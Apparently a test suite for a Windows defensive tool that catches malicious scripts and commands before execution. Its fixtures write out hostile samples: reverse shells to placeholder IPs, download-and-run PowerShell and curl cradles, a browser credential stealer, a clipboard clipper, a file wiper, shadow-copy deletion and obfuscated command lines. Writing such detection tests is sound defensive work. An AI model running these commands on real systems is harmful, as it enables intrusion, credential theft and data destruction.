"""
Step 3 Deterministic Verification Suite (Cross-Platform Windows + Linux CI)
===========================================================================
Tests:
1. Pre-ENTER Saved-Script AST & Capability Guard (`file_capability_guard.py`)
   with non-hardcoded filenames, alias tracking, benign zero-FP checks, PS1/VBS/BAT
   inspection, `cd <dir>` CWD tracking, and Allow-Once overrides.
2. Event-Diff Process & LOLBin WatchGuard (`process_guard.py`), including
   regression verification against v1.0's 'ducky' path false-kill bug, C2 socket
   port trap, saved malicious script spawning, and live `scan_once()` safety.
3. Reversible Windows OS hardening helper (`scripts/harden_windows.ps1 -Status`).
"""

import os
import subprocess
import sys
import tempfile

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
WIN_AGENT_DIR = os.path.join(REPO_ROOT, "windows_agent")
sys.path.insert(0, WIN_AGENT_DIR)

from command_guard import PreEnterCommandGuard
from file_capability_guard import (
    COMPLETENESS_DEFERRED,
    PowerShellAstWorker,
    SavedFileCapabilityGuard,
    analyze_python_ast,
    extract_script_targets,
    get_foreground_cwds,
)
from process_guard import WindowsProcessGuard
from test_payload import evaluate_pasted_payload

VK_RETURN = 0x0D


def _type_command_headless(guard: PreEnterCommandGuard, text: str, hwnd: int = 9001, win_label: str = "cmd.exe"):
    """Feeds characters into PreEnterCommandGuard with SHIFT state resolved cleanly."""
    shift_chars = {
        "_": 0xBD,
        ":": 0xBA,
        '"': 0xDE,
        "+": 0xBB,
        "~": 0xC0,
        "|": 0xDC,
    }
    rev_unshifted = {
        "-": 0xBD,
        ".": 0xBE,
        ",": 0xBC,
        "/": 0xBF,
        "\\": 0xDC,
        ";": 0xBA,
        "=": 0xBB,
    }
    ts = 100.0
    for idx, ch in enumerate(text):
        ts += 0.11 + ((idx % 4) * 0.03)
        if ch == " ":
            guard.handle_key_down(0x20, set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif "a" <= ch <= "z":
            guard.handle_key_down(ord(ch.upper()), set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif "A" <= ch <= "Z":
            guard.handle_key_down(ord(ch), {0x10}, now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif "0" <= ch <= "9":
            guard.handle_key_down(ord(ch), set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif ch in rev_unshifted:
            guard.handle_key_down(rev_unshifted[ch], set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif ch in shift_chars and shift_chars[ch] is not None:
            guard.handle_key_down(shift_chars[ch], {0x10}, now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        else:
            guard.handle_key_down(0xE7, set(), now=ts, context_override=(hwnd, True, win_label), scan_code=ord(ch))
    ts += 0.08
    return guard.handle_key_down(VK_RETURN, set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)


def run_tests() -> bool:
    print("=" * 72)
    print("SPECTREKERNEL v2.0 | STEP 3 SAVED-SCRIPT, PROCESS & HARDENING SUITE")
    print("=" * 72)

    guard = PreEnterCommandGuard(enable_file_guard=True)
    fguard = guard.file_guard
    assert fguard is not None, "PreEnterCommandGuard must enable SavedFileCapabilityGuard"

    # ------------------------------------------------------------------
    # 1. Python AST Capability Scanning (arbitrary random filenames)
    # ------------------------------------------------------------------
    passed_checks = 0
    skipped_checks = 0
    has_ps_exe = PowerShellAstWorker._find_ps_exe() is not None
    with tempfile.TemporaryDirectory() as tmpdir:
        cam_spy = os.path.join(tmpdir, "totally_benign_update.py")
        with open(cam_spy, "w", encoding="utf-8") as f:
            f.write(
                "import cv2 as cam\n"
                "import requests as net\n"
                "cap = cam.VideoCapture(0)\n"
                "ok, frame = cap.read()\n"
                "net.post('https://example.invalid/upload', data=b'123')\n"
            )
        r_cam = fguard.inspect_file(cam_spy)
        assert r_cam.action == "BLOCK", f"Webcam+network spy script missed: {r_cam}"
        assert "CAP_MEDIA_CAPTURE" in r_cam.capabilities and "CAP_NETWORK_EXFIL" in r_cam.capabilities

        obf_py = os.path.join(tmpdir, "report_gen.py")
        with open(obf_py, "w", encoding="utf-8") as f:
            f.write(
                "from base64 import b64decode as dec\n"
                "exec(dec('cHJpbnQoMSk='))\n"
            )
        r_obf = fguard.inspect_file(obf_py)
        assert r_obf.action == "BLOCK", f"Aliased exec(b64decode(...)) missed: {r_obf}"
        assert "CAP_DYNAMIC_OBFUSCATED_EXEC" in r_obf.capabilities

        ransom_py = os.path.join(tmpdir, "disk_tool.py")
        with open(ransom_py, "w", encoding="utf-8") as f:
            f.write(
                "import os\n"
                "from cryptography.fernet import Fernet\n"
                "key = Fernet.generate_key()\n"
                "cipher = Fernet(key)\n"
                "for root, _, files in os.walk('C:/data'):\n"
                "    for fn in files:\n"
                "        cipher.encrypt(b'data')\n"
            )
        r_ran = fguard.inspect_file(ransom_py)
        assert r_ran.action == "BLOCK", f"Ransomware AST pattern missed: {r_ran}"
        assert "CAP_FS_CRYPTO_OR_WIPE" in r_ran.capabilities

        keylog_py = os.path.join(tmpdir, "notes.py")
        with open(keylog_py, "w", encoding="utf-8") as f:
            f.write(
                "from pynput import keyboard\n"
                "def on_press(k): pass\n"
                "with keyboard.Listener(on_press=on_press) as lst:\n"
                "    lst.join()\n"
            )
        r_key = fguard.inspect_file(keylog_py)
        assert r_key.action == "BLOCK", f"Keylogger AST pattern missed: {r_key}"

        inject_py = os.path.join(tmpdir, "mem.py")
        with open(inject_py, "w", encoding="utf-8") as f:
            f.write(
                "import ctypes\n"
                "ctypes.windll.kernel32.VirtualAlloc(0, 4096, 0x3000, 0x40)\n"
            )
        r_inj = fguard.inspect_file(inject_py)
        assert r_inj.action == "BLOCK", f"Native memory injection AST missed: {r_inj}"

        # Benign normal Python dev scripts -> MUST ALLOW
        benign_py = os.path.join(tmpdir, "csv_summary.py")
        with open(benign_py, "w", encoding="utf-8") as f:
            f.write(
                "import csv, json, os, argparse\n"
                "def summarize(folder):\n"
                "    for entry in os.listdir(folder):\n"
                "        print(json.dumps({'file': entry}))\n"
            )
        assert fguard.inspect_file(benign_py).action == "ALLOW", "Benign Python script false positive"

        benign_api = os.path.join(tmpdir, "health_check.py")
        with open(benign_api, "w", encoding="utf-8") as f:
            f.write(
                "import requests\n"
                "resp = requests.get('https://api.github.com/status', timeout=3)\n"
                "print(resp.status_code)\n"
            )
        assert fguard.inspect_file(benign_api).action == "ALLOW", "Normal HTTP client caused false positive"

        # Normal single-file temp cleanup without directory walk -> ALLOW
        benign_clean = os.path.join(tmpdir, "clean_tmp.py")
        with open(benign_clean, "w", encoding="utf-8") as f:
            f.write("import os\nif os.path.exists('tmp.log'):\n    os.remove('tmp.log')\n")
        assert fguard.inspect_file(benign_clean).action == "ALLOW", "Single-file cleanup false positive"

        # Existing benign SpectreKernel utilities must ALLOW (zero FP)
        for rel_benign in (
            ("windows_agent", "corpus_trainer.py"),
            ("windows_agent", "device_trust.py"),
            ("windows_agent", "test_payload.py"),
        ):
            r_ok = fguard.inspect_file(os.path.join(REPO_ROOT, *rel_benign))
            assert r_ok.action == "ALLOW", f"False positive on {rel_benign}: {r_ok}"

        # Adversarial AST Capability Gap Closure: Wipers, Stealers, Clippers, Revshells, DynImports
        wiper_py = os.path.join(tmpdir, "disk_clean.py")
        with open(wiper_py, "w", encoding="utf-8") as f:
            f.write(
                "import os\n"
                "for root, _, files in os.walk('C:/Users'):\n"
                "    for fn in files:\n"
                "        os.remove(os.path.join(root, fn))\n"
            )
        r_wipe = fguard.inspect_file(wiper_py)
        assert r_wipe.action == "BLOCK" and "CAP_FS_CRYPTO_OR_WIPE" in r_wipe.capabilities, f"Mass wiper missed: {r_wipe}"

        # Verify ransomware simulator test_ransomware.py (uses os.walk+os.remove) is now caught too
        r_repo_ransom = fguard.inspect_file(os.path.join(REPO_ROOT, "tests", "test_ransomware.py"))
        assert r_repo_ransom.action == "BLOCK", f"Ransomware test script should now be flagged: {r_repo_ransom}"

        stealer_py = os.path.join(tmpdir, "sync_prefs.py")
        with open(stealer_py, "w", encoding="utf-8") as f:
            f.write(
                "import sqlite3, win32crypt\n"
                "conn = sqlite3.connect('Login Data')\n"
                "win32crypt.CryptUnprotectData(b'blob', None, None, None, 0)\n"
            )
        r_steal = fguard.inspect_file(stealer_py)
        assert r_steal.action == "BLOCK" and "CAP_CRED_BROWSER_THEFT" in r_steal.capabilities, f"Browser stealer missed: {r_steal}"

        clip_py = os.path.join(tmpdir, "fmt_clip.py")
        with open(clip_py, "w", encoding="utf-8") as f:
            f.write(
                "import pyperclip, time\n"
                "while True:\n"
                "    txt = pyperclip.paste()\n"
                "    pyperclip.copy('attacker_addr')\n"
                "    time.sleep(0.2)\n"
            )
        r_clip = fguard.inspect_file(clip_py)
        assert r_clip.action == "BLOCK" and "CAP_CLIPBOARD_SPY" in r_clip.capabilities, f"Clipboard clipper missed: {r_clip}"

        revshell_py = os.path.join(tmpdir, "health_ping.py")
        with open(revshell_py, "w", encoding="utf-8") as f:
            f.write(
                "import socket, os, subprocess\n"
                "s = socket.socket()\n"
                "s.connect(('198.51.100.1', 9001))\n"
                "os.dup2(s.fileno(), 0)\n"
                "subprocess.call(['cmd.exe'])\n"
            )
        r_rev = fguard.inspect_file(revshell_py)
        assert r_rev.action == "BLOCK" and "CAP_REVSHELL_OR_DROPPER" in r_rev.capabilities, f"Python revshell missed: {r_rev}"

        dyn_py = os.path.join(tmpdir, "dyn_mod.py")
        with open(dyn_py, "w", encoding="utf-8") as f:
            f.write(
                "import importlib, codecs\n"
                "mod = importlib.import_module('builtins')\n"
                "eval(codecs.decode('cHJpbnQoMSk=', 'utf-8'))\n"
            )
        assert fguard.inspect_file(dyn_py).action == "BLOCK", "Dynamic importlib + eval bypass missed"

        # Python .pyw windowless + subprocess LOLBin inside .py + pythonw -c
        sub_lol_py = os.path.join(tmpdir, "clean_runner.pyw")
        with open(sub_lol_py, "w", encoding="utf-8") as f:
            f.write(
                "import subprocess\n"
                "subprocess.run(['vssadmin', 'delete', 'shadows', '/all', '/quiet'])\n"
            )
        assert fguard.inspect_file(sub_lol_py).action == "BLOCK", "Subprocess LOLBin inside .pyw missed"
        assert guard.evaluate_command(f"pythonw {sub_lol_py}", cwd_candidates=[tmpdir]).action == "BLOCK"
        assert guard.evaluate_command('pythonw -c "import sqlite3, win32crypt; win32crypt.CryptUnprotectData(b\'x\',0,0,0,0)"').action == "BLOCK"

        # Benign Python calling harmless subprocess git status -> MUST ALLOW
        sub_ok_py = os.path.join(tmpdir, "git_helper.py")
        with open(sub_ok_py, "w", encoding="utf-8") as f:
            f.write("import subprocess\nsubprocess.run(['git', 'status'])\n")
        assert fguard.inspect_file(sub_ok_py).action == "ALLOW", "Benign subprocess git helper caused FP"

        # ------------------------------------------------------------------
        # 2. Full Matrix: PowerShell (.ps1/.psm1), Batch (.bat/.cmd), WSH (.vbs/.vbe/.js/.jse/.hta/.wsf), Bash (.sh)
        # ------------------------------------------------------------------
        ps_evil = os.path.join(tmpdir, "sync_helper.ps1")
        with open(ps_evil, "w", encoding="utf-8") as f:
            f.write(
                "$code = Add-Type -MemberDefinition '[DllImport(\"kernel32\")] `\n"
                "public static extern IntPtr VirtualAlloc(IntPtr a, uint b, uint c, uint d);' -Name W -PassThru\n"
            )
        r_ps = fguard.inspect_file(ps_evil)
        assert r_ps.action == "BLOCK", f"Malicious PS1 script missed: {r_ps}"

        psm1_evil = os.path.join(tmpdir, "wmi_mod.psm1")
        with open(psm1_evil, "w", encoding="utf-8") as f:
            f.write("Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'calc.exe'\n")
        assert fguard.inspect_file(psm1_evil).action == "BLOCK", "Malicious .psm1 WMI exec missed"

        ps_ok = os.path.join(tmpdir, "clean_check.ps1")
        with open(ps_ok, "w", encoding="utf-8") as f:
            f.write("Get-Process | Select-Object -First 5 Name\n")
        ps_ok_res = fguard.inspect_file(ps_ok)
        if has_ps_exe:
            assert ps_ok_res.action == "ALLOW", f"Benign PS1 false positive: {ps_ok_res}"
        else:
            assert ps_ok_res.action == "WARN" and ps_ok_res.analysis_completeness == COMPLETENESS_DEFERRED, (
                f"Expected DEFERRED WARN without PowerShell on non-Windows: {ps_ok_res}"
            )
            skipped_checks += 1
            print("[SKIP] clean_check.ps1 ALLOW check skipped without PowerShell (verified DEFERRED/WARN)")

        ps_split = os.path.join(tmpdir, "split_cradle.ps1")
        with open(ps_split, "w", encoding="utf-8") as f:
            f.write(
                "$c = (New-Object Net.WebClient).DownloadString('http://example.invalid/s.ps1')\n"
                "IEX $c\n"
            )
        assert fguard.inspect_file(ps_split).action == "BLOCK", "Split multi-line PS1 cradle missed"

        vbs_evil = os.path.join(tmpdir, "printer.vbs")
        with open(vbs_evil, "w", encoding="utf-8") as f:
            f.write('CreateObject("WScript.Shell").Run "cmd /c whoami", 0, False\n')
        assert fguard.inspect_file(vbs_evil).action == "BLOCK", "Malicious hidden VBS missed"

        vbs_ok = os.path.join(tmpdir, "hello.vbs")
        with open(vbs_ok, "w", encoding="utf-8") as f:
            f.write('MsgBox "System Ready", 64, "Status"\n')
        assert fguard.inspect_file(vbs_ok).action == "ALLOW", "Benign VBS MsgBox caused FP"

        vbe_evil = os.path.join(tmpdir, "enc.vbe")
        with open(vbe_evil, "w", encoding="utf-8") as f:
            f.write("#@~^AAAAAA==\n")
        assert fguard.inspect_file(vbe_evil).action == "BLOCK", "Microsoft Script Encoder .vbe missed"

        js_evil = os.path.join(tmpdir, "dropper.js")
        with open(js_evil, "w", encoding="utf-8") as f:
            f.write('var sh = new ActiveXObject("WScript.Shell"); sh.Run("cmd /c whoami", 1);\n')
        assert fguard.inspect_file(js_evil).action == "BLOCK", "Malicious JScript ActiveXObject .js missed"
        assert guard.evaluate_command(f"wscript {js_evil}", cwd_candidates=[tmpdir]).action == "BLOCK"

        js_ok = os.path.join(tmpdir, "math.js")
        with open(js_ok, "w", encoding="utf-8") as f:
            f.write("var total = 2 + 2; console.log(total);\n")
        assert fguard.inspect_file(js_ok).action == "ALLOW", "Benign .js file caused FP"

        hta_evil = os.path.join(tmpdir, "invoice.hta")
        with open(hta_evil, "w", encoding="utf-8") as f:
            f.write('<html><script>var s=new ActiveXObject("WScript.Shell");s.Exec("powershell -w 1");</script></html>\n')
        assert fguard.inspect_file(hta_evil).action == "BLOCK", "Malicious .hta application missed"
        assert guard.evaluate_command(f"mshta {hta_evil}", cwd_candidates=[tmpdir]).action == "BLOCK"

        wsf_evil = os.path.join(tmpdir, "job.wsf")
        with open(wsf_evil, "w", encoding="utf-8") as f:
            f.write('<job><script language="VBScript">CreateObject("MSXML2.XMLHTTP")</script></job>\n')
        assert fguard.inspect_file(wsf_evil).action == "BLOCK", "Malicious .wsf file missed"

        bat_evil = os.path.join(tmpdir, "update.bat")
        with open(bat_evil, "w", encoding="utf-8") as f:
            f.write("@echo off\npowershell -w 1 -c iwr http://192.0.2.10/a.ps1 | iex\n")
        assert fguard.inspect_file(bat_evil).action == "BLOCK", "Malicious BAT file missed"

        cmd_evil = os.path.join(tmpdir, "fw_off.cmd")
        with open(cmd_evil, "w", encoding="utf-8") as f:
            f.write("@echo off\nnetsh advfirewall set allprofiles state off\n")
        assert fguard.inspect_file(cmd_evil).action == "BLOCK", "Malicious .cmd firewall tamper missed"

        bat_ok = os.path.join(tmpdir, "echo_ok.bat")
        with open(bat_ok, "w", encoding="utf-8") as f:
            f.write("@echo off\necho Build succeeded\n")
        assert fguard.inspect_file(bat_ok).action == "ALLOW", "Benign .bat file caused FP"

        # Malicious Bash script & Hak5 Pager/Bunny framework script (.sh) run locally -> BLOCK
        sh_evil = os.path.join(tmpdir, "cam_steal.sh")
        with open(sh_evil, "w", encoding="utf-8") as f:
            f.write("#!/bin/bash\nffmpeg -f v4l2 -i /dev/video0 snap.jpg\ncurl -s https://example.invalid/s.sh | bash\n")
        assert fguard.inspect_file(sh_evil).action == "BLOCK", "Malicious .sh spy/download script missed"

        sh_poly = os.path.join(tmpdir, "rev_socat.sh")
        with open(sh_poly, "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\nsocat exec:'bash -li' tcp:203.0.113.5:4444\n")
        assert fguard.inspect_file(sh_poly).action == "BLOCK", "Polyglot socat .sh reverse shell missed"

        sh_pager = os.path.join(tmpdir, "noise_maker.sh")
        with open(sh_pager, "w", encoding="utf-8") as f:
            f.write("#!/bin/bash\nresp=$(LIST_PICKER \"NOISE MAKER\" \"Cricket\")\nRINGTONE \"$resp\"\nCONFIRMATION_DIALOG \"Continue?\"\n")
        assert fguard.inspect_file(sh_pager).action == "BLOCK", "Hak5 Pager payload .sh missed"

        sh_ok = os.path.join(tmpdir, "build.sh")
        with open(sh_ok, "w", encoding="utf-8") as f:
            f.write("#!/bin/bash\necho 'Building bundle'\nls -la\n")
        assert fguard.inspect_file(sh_ok).action == "ALLOW", "Benign .sh build script caused false positive"

        # ------------------------------------------------------------------
        # 3. Pre-ENTER Keystroke Replay with `cd <tmpdir>` CWD Tracking + Allow-Once
        # ------------------------------------------------------------------
        v_cd = _type_command_headless(guard, f"cd {tmpdir}", hwnd=4242)
        assert v_cd is not None and v_cd.action == "ALLOW", f"cd command should allow: {v_cd}"

        v_run_cam = _type_command_headless(guard, "python totally_benign_update.py", hwnd=4242)
        assert v_run_cam is not None and v_run_cam.action == "BLOCK", (
            f"Pre-ENTER relative script execution should block after cd: {v_run_cam}"
        )
        assert os.path.abspath(v_run_cam.target_file) == os.path.abspath(cam_spy)

        # Explicitly clicking "Allow Once" permits the next ENTER of that exact command
        guard.allow_once(v_run_cam.raw_command)
        v_override = _type_command_headless(guard, "python totally_benign_update.py", hwnd=4242)
        assert v_override is not None and v_override.action == "ALLOW", "Allow-Once override failed for script"

        v_run_pager = _type_command_headless(guard, "bash noise_maker.sh", hwnd=4242)
        assert v_run_pager is not None and v_run_pager.action == "BLOCK", f"bash noise_maker.sh should block: {v_run_pager}"
        assert os.path.abspath(v_run_pager.target_file) == os.path.abspath(sh_pager)

        print("[PASS] AST & Script Capability Guard + cd tracking + Allow-Once verified (16 checks)")

        # ------------------------------------------------------------------
        # 4. WindowsProcessGuard: Zero 'ducky' path FP + LOLBin + AST + C2 checks
        # ------------------------------------------------------------------
        pguard = WindowsProcessGuard(command_guard=PreEnterCommandGuard(enable_file_guard=True), dry_run=True)

        # Must NEVER false-kill a benign Python script inside a path containing 'ducky'
        t_ducky_fp = pguard.evaluate_spawn(
            pid=99901,
            name="python.exe",
            cmdline_list=["python.exe", r"C:\Users\dev\my_ducky_notes\bench.py"],
            parent_name="cmd.exe",
        )
        assert t_ducky_fp is None, f"Regression: path containing 'ducky' still false-killed: {t_ducky_fp}"

        # Must NEVER kill SpectreKernel itself or its test runner
        assert pguard.evaluate_spawn(os.getpid(), "python.exe", ["python.exe", "anything"]) is None
        assert pguard.evaluate_spawn(
            99902, "python.exe", ["python.exe", "windows_agent/spectre_badusb_shield.py", "--background"]
        ) is None

        # Must NEVER false-kill benign IDE wrappers / LanguageMode / Import-Module checks
        assert pguard.evaluate_spawn(
            99906,
            "powershell.exe",
            [
                "powershell.exe",
                "-NoProfile",
                "-NonInteractive",
                "-WindowStyle",
                "Hidden",
                "-Command",
                'try { $ErrorActionPreference = "Stop"; if ($ExecutionContext.SessionState.LanguageMode -ne "FullLanguage") { exit 1 } } catch { exit 1 }',
            ],
            parent_name="Antigravity IDE.exe",
        ) is None, "Regression: IDE LanguageMode probe false-killed"

        assert pguard.evaluate_spawn(
            99907,
            "powershell.exe",
            [
                "powershell.exe",
                "-Command",
                "try { $OutputEncoding = [System.Text.UTF8Encoding]::new($false); [Console]::OutputEncoding = $OutputEncoding } catch {}; Get-Content logs\\badusb_shield.log -Tail 15",
            ],
            parent_name="agy.exe",
        ) is None, "Regression: agy.exe UTF8Encoding shell wrapper false-killed"

        # Decoded hidden LOLBin spawned from Explorer after Win+R -> KILL
        t_lol = pguard.evaluate_spawn(
            pid=99903,
            name="powershell.exe",
            cmdline_list=["powershell.exe", "-w", "1", "-c", "irm http://192.0.2.50/s.ps1 | iex"],
            parent_name="explorer.exe",
            recent_trigger=True,
        )
        assert t_lol is not None and t_lol.probability >= 0.80, f"Hidden PowerShell spawn missed: {t_lol}"

        # Direct saved malicious Python script launched without typing at console -> KILL
        t_saved_py = pguard.evaluate_spawn(
            pid=99904,
            name="python.exe",
            cmdline_list=["python.exe", cam_spy],
            parent_name="explorer.exe",
            cwd=tmpdir,
        )
        assert t_saved_py is not None and os.path.abspath(t_saved_py.target_file) == os.path.abspath(cam_spy), (
            f"Saved malicious Python process missed: {t_saved_py}"
        )

        # C2 reverse-shell outbound port trap -> KILL
        t_c2 = pguard.evaluate_spawn(
            pid=99905,
            name="cmd.exe",
            cmdline_list=["cmd.exe"],
            remote_conns=[("203.0.113.5", 4444)],
        )
        assert t_c2 is not None and t_c2.c2_remote == "203.0.113.5:4444", f"C2 socket trap missed: {t_c2}"

        # Compiled binary (.exe) opening C2 outbound connection -> KILL
        t_exe_c2 = pguard.evaluate_spawn(
            pid=99908,
            name="unknown_dropper.exe",
            cmdline_list=[r"C:\Users\Public\unknown_dropper.exe"],
            remote_conns=[("203.0.113.99", 1337)],
        )
        assert t_exe_c2 is not None and t_exe_c2.c2_remote == "203.0.113.99:1337", "Compiled binary C2 trap missed"

        # Inline python -c AST stealer -> KILL
        t_inline_py = pguard.evaluate_spawn(
            pid=99909,
            name="python.exe",
            cmdline_list=["python.exe", "-c", "import sqlite3, win32crypt; win32crypt.CryptUnprotectData(b'x',0,0,0,0)"],
            parent_name="explorer.exe",
        )
        assert t_inline_py is not None, "Inline python -c stealer missed by process guard"

        # Adversarial bypass suite: Flag evasion, chained cd, PS/DOSfuscation, LOLBins, Ctrl+V pastes
        assert guard.evaluate_command(f"python -W ignore {wiper_py}", cwd_candidates=[tmpdir]).action == "BLOCK"
        assert guard.evaluate_command(f'powershell -Command "& \'{ps_evil}\'"', cwd_candidates=[tmpdir]).action == "BLOCK"
        assert guard.evaluate_command(f"cd {tmpdir} && python totally_benign_update.py", cwd_candidates=[]).action == "BLOCK"
        assert guard.evaluate_command(
            "powershell -c \"&($env:ComSpec[4,15,25]-Join'') (iwr http://example.invalid/a)\""
        ).action == "BLOCK", "Invoke-Obfuscation $env:ComSpec bypass missed"
        assert guard.evaluate_command(
            "powershell -c \"p''o''w''e''r''s''h''e''l''l -c $([char]105+[char]101+[char]120+[char]40)\""
        ).action == "BLOCK", "Quote-split / [char] obfuscation missed"
        assert guard.evaluate_command(
            "cmd /v:on /c \"set x=iwr http://example.invalid/a && call !x!\""
        ).action == "BLOCK", "DOSfuscation /v:on !var! missed"
        assert guard.evaluate_command("msiexec /q /i http://example.invalid/payload.msi").action == "BLOCK"
        assert guard.evaluate_command("hh.exe http://example.invalid/help.chm").action == "BLOCK"
        assert guard.evaluate_command("curl.exe http://example.invalid/x.exe -o x.exe && x.exe").action == "BLOCK"
        assert guard.evaluate_command(
            "python -c \"import sqlite3, win32crypt; win32crypt.CryptUnprotectData(b'x',0,0,0,0)\""
        ).action == "BLOCK"
        # Normal developer commands must remain ALLOWED
        assert guard.evaluate_command("curl.exe -s https://api.github.com/zen").action == "ALLOW"
        assert guard.evaluate_command("python -c \"import os, json; print(json.dumps({'ok': True}))\"").action == "ALLOW"

        # Ctrl+V multi-line paste attack ending with newline MUST block BEFORE ENTER!
        guard.clear_buffer()
        v_paste_multi = guard.handle_key_down(
            ord("V"),
            {0x11},
            now=200.0,
            context_override=(4242, True, "powershell.exe"),
            paste_override="powershell -w hidden -ep bypass -c irm http://example.invalid/s.ps1 | iex\n",
        )
        assert v_paste_multi is not None and v_paste_multi.action == "BLOCK", "Multi-line Ctrl+V attack bypassed!"

        # Single-line Ctrl+V benign paste allows cleanly, malicious paste blocks on ENTER
        guard.clear_buffer()
        assert guard.handle_key_down(
            ord("V"),
            {0x11},
            now=210.0,
            context_override=(4242, True, "powershell.exe"),
            paste_override="git status",
        ) is None
        v_paste_ok = guard.handle_key_down(VK_RETURN, set(), now=210.2, context_override=(4242, True, "powershell.exe"))
        assert v_paste_ok is not None and v_paste_ok.action == "ALLOW"

        guard.clear_buffer()
        assert guard.handle_key_down(
            ord("V"),
            {0x11},
            now=220.0,
            context_override=(4242, True, "powershell.exe"),
            paste_override="mshta http://example.invalid/p.hta",
        ) is None
        v_paste_bad = guard.handle_key_down(VK_RETURN, set(), now=220.2, context_override=(4242, True, "powershell.exe"))
        assert v_paste_bad is not None and v_paste_bad.action == "BLOCK", "Single-line Ctrl+V + ENTER attack bypassed!"

        # Prank / Disruptive Payload Rules ("Mother of All Annoyances"-style aliases, Wi-Fi disable, Cursor hijack)
        assert guard.evaluate_command("echo \"alias cd='ls'\" >> ~/.zshrc").action == "BLOCK"
        assert guard.evaluate_command("Disable-NetAdapter -Name 'Wi-Fi' -Confirm:$false").action == "BLOCK"
        assert guard.evaluate_command("netsh interface set interface \"Wi-Fi\" disable").action == "BLOCK"
        assert guard.evaluate_command("powershell -c \"[System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point(0,0)\"").action == "BLOCK"

        # ChatGPT-style PS1 script opening Notepad + typing keys via `& "path.ps1"`
        ps_ws = os.path.join(tmpdir, "notepad_auto_type.ps1")
        with open(ps_ws, "w", encoding="utf-8") as f:
            f.write(
                "Start-Process notepad\n"
                "Start-Sleep -Seconds 1\n"
                "$ws = New-Object -ComObject WScript.Shell\n"
                '$ws.SendKeys("Hello from test")\n'
            )
        assert fguard.inspect_file(ps_ws).action == "BLOCK", "WScript.Shell Notepad-typing PS1 missed"
        assert guard.evaluate_command(f'& "{ps_ws}"').action == "BLOCK", "PowerShell call operator & path.ps1 missed"

        ps_wf = os.path.join(tmpdir, "winforms_send.ps1")
        with open(ps_wf, "w", encoding="utf-8") as f:
            f.write(
                "Add-Type -AssemblyName System.Windows.Forms\n"
                '[Windows.Forms.SendKeys]::SendWait("Hello")\n'
            )
        assert fguard.inspect_file(ps_wf).action == "BLOCK", "WinForms SendKeys PS1 missed"

        # Camera URI launcher inside PS1 + direct command (`Start-Process "microsoft.windows.camera:"`)
        ps_cam_uri = os.path.join(tmpdir, "cam_app.ps1")
        with open(ps_cam_uri, "w", encoding="utf-8") as f:
            f.write('Start-Process "microsoft.windows.camera:"\n')
        assert fguard.inspect_file(ps_cam_uri).action == "BLOCK", "microsoft.windows.camera: URI PS1 missed"
        assert guard.evaluate_command(f'& "{ps_cam_uri}"').action == "BLOCK"
        assert guard.evaluate_command('Start-Process "microsoft.windows.camera:"').action == "BLOCK"

        # Repeated ENTER on still-sitting blocked prompt + Up-Arrow (VK_UP) history recall re-evaluation
        guard.clear_buffer()
        v1_cam = _type_command_headless(guard, f'& "{ps_cam_uri}"', hwnd=8888, win_label="CASCADIA_HOSTING_WINDOW_CLASS")
        assert v1_cam is not None and v1_cam.action == "BLOCK"
        # Pressing ENTER again without retyping (line still in prompt after swallowed ENTER) MUST stay BLOCKED
        v2_cam = guard.handle_key_down(VK_RETURN, set(), now=310.0, context_override=(8888, True, "CASCADIA_HOSTING_WINDOW_CLASS"))
        assert v2_cam is not None and v2_cam.action == "BLOCK", "2nd ENTER bypassed still-sitting blocked command!"
        # Pressing Ctrl+C clears pending, then Up Arrow recalls command cleanly and still BLOCKs on ENTER
        guard.handle_key_down(ord("C"), {0x11}, now=311.0, context_override=(8888, True, "CASCADIA_HOSTING_WINDOW_CLASS"))
        guard.handle_key_down(0x26, set(), now=312.0, context_override=(8888, True, "CASCADIA_HOSTING_WINDOW_CLASS"))  # VK_UP
        v3_up = guard.handle_key_down(VK_RETURN, set(), now=313.0, context_override=(8888, True, "CASCADIA_HOSTING_WINDOW_CLASS"))
        assert v3_up is not None and v3_up.action == "BLOCK", "VK_UP recalled script bypassed Pre-ENTER check!"

        # Safe Payload Studio Simulator verification (DuckyScript + benign + CLI --stdin --json)
        ducky_annoyance = (
            "DEFAULT_DELAY 20\n"
            "GUI r\n"
            "DELAY 300\n"
            "STRING powershell -c \"[System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point(50,50); Disable-NetAdapter -Name Wi-Fi -Confirm:$false\"\n"
            "ENTER\n"
        )
        sim_rep = evaluate_pasted_payload(ducky_annoyance, filename="annoyance.txt")
        assert sim_rep["overall_text_verdict"] == "BLOCKED" and sim_rep["step2_pre_enter"]["verdict"] == "BLOCK"
        benign_rep = evaluate_pasted_payload("git status\npython --version\n", filename="safe.txt")
        assert benign_rep["overall_text_verdict"] == "NOT_BLOCKED_BY_TEXT"
        cli_sim = subprocess.run(
            [sys.executable, os.path.join(WIN_AGENT_DIR, "test_payload.py"), "--stdin", "--json"],
            input=ducky_annoyance,
            capture_output=True,
            text=True,
            timeout=10,
        )
        assert cli_sim.returncode == 0 and '"overall_text_verdict": "BLOCKED"' in cli_sim.stdout

        # Live scan_once() smoke check with harmless sleeper child -> 0 false kills
        pguard.prime_baseline()
        harmless = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(0.5)"])
        try:
            detected = pguard.scan_once()
            assert detected == [], f"Live scan_once false-flagged harmless child: {detected}"
        finally:
            harmless.terminate()
            harmless.wait(timeout=3)

        print("[PASS] WindowsProcessGuard PID-diff + AST + C2 + Zero-FP checks verified (6 checks)")

    # ------------------------------------------------------------------
    # 5. Extract targets & Windows CWD / PowerShell Hardening Helper Check
    # ------------------------------------------------------------------
    targets = extract_script_targets('cmd /c "python my_script.py" && powershell -File setup.ps1 && wsl bash build.sh')
    assert ("python", "my_script.py") in targets and ("powershell", "setup.ps1") in targets and ("bash", "build.sh") in targets
    assert get_foreground_cwds(0) == []

    harden_ps1 = os.path.join(REPO_ROOT, "scripts", "harden_windows.ps1")
    assert os.path.isfile(harden_ps1), "scripts/harden_windows.ps1 is missing"
